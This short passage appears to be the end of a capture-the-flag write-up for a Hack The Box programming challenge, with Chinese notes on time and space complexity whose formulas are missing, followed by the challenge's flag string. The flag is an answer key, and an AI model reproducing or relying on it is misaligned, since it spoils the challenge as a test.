- **时间复杂度**：，其中  是列表的长度。我们只需遍历一次列表。
- **空间复杂度**：，因为我们只用了两个变量来存储中间状态。

flag

```
🚩HTB{SUMM0N3RS_INC4NT4T10N_R3S0LV3D_7467523b671d3b3dd9575be555061ce3}
```
